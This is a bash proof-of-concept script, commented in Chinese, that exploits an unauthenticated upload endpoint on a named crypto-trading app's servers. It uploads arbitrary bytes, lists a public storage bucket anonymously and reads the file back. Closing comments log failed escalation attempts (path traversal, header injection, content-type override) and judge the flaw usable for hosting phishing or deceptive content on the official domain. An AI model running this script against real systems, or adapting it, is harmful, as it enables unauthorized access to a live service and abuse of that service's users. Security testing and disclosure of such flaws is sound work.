#!/usr/bin/env bash
# BitradeX 类 App 上报接口未授权上传 -> 公开桶回读 四步闭环
# 用法: BASE=https://app.bitradex.ai STATIC=https://static2.bitradex.co bash rpt_upload_probe.sh
# 复验补充见文件末尾注释（finding#277）
set -u
BASE=${BASE:-https://app.bitradex.ai}
STATIC=${STATIC:-https://static2.bitradex.co}
UA=${UA:-"Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"}
UID_H=${UID_H:-70000000001}
DEV=${DEV:-7AC38C1E-BFC8-486D-8FBE-5E2D5786FA9F}
MARK="PROBE-$(head -c 8 /dev/urandom | od -An -tx1 | tr -d ' \n')"
CURL="curl -sk --noproxy * -A $UA"

echo "[0] 判活 / 确认无鉴权"
$CURL -H "uid: $UID_H" -H "device-id: $DEV" "$BASE/v1/app/public/user/rpt/check"; echo

echo "[1] 上传（无 Authorization，任意字节，.zip + application/zip）"
printf '%s harmless upload test\n' "$MARK" > /tmp/probe_$MARK.zip
$CURL -H "uid: $UID_H" -H "device-id: $DEV" \
  -F "file=@/tmp/probe_$MARK.zip;type=application/zip" \
  "$BASE/v1/app/public/user/rpt/upload"; echo

echo "[2] 匿名列桶定位新键（时间戳前缀）"
PREFIX="app/user/rpt/$(date -u +%Y%m%d)_"
$CURL "$STATIC/?list-type=2&prefix=$PREFIX&max-keys=1000" \
  | tr '<' '\n' | grep -i '^Key>' | tail -5

echo "[3] 匿名回读 + sha256 对比"
LOCAL_SUM=$(sha256sum /tmp/probe_$MARK.zip | cut -d' ' -f1)
echo "local  sha256=$LOCAL_SUM"
echo "手工取上一步最新 Key，然后："
echo "  $CURL -o /tmp/got.zip -D - \"$STATIC/<KEY>\" && sha256sum /tmp/got.zip"

# ---------------------------------------------------------------
# 复验补充（2026-11-04 finding_id=277，同一接口同一利用面）
# 1) 10MB 级任意内容同样成功，无大小/频次限制：
#    对象 app/user/rpt/20261104_183549_fa78dc73.zip Size=10485880
# 2) 升级尝试全部阴性（别再重复走）：
#    - 对象键由服务端 时间戳+随机8hex 生成，filename 穿越无效：
#      filename "..\..\admin\artx.zip" 落点仍是 app/user/rpt/xxx.zip
#    - uid 注入路径/特殊字符（含 /../;）-> 网关 502，非应用错误
#    - 仅 application/zip 通过；text/html、image/svg+xml、text/plain -> "文件类型不合法"
#    - S3 匿名签名覆盖 ?response-content-type=text/html -> HTTP 400；回源固定 application/zip
#    - 后端为 S3 对象存储，不解压/不执行 -> 不能升级 WebShell/服务器权限
# 结论：可做的是"官方域名任意内容托管"（钓鱼/供应链欺骗），不是 RCE。
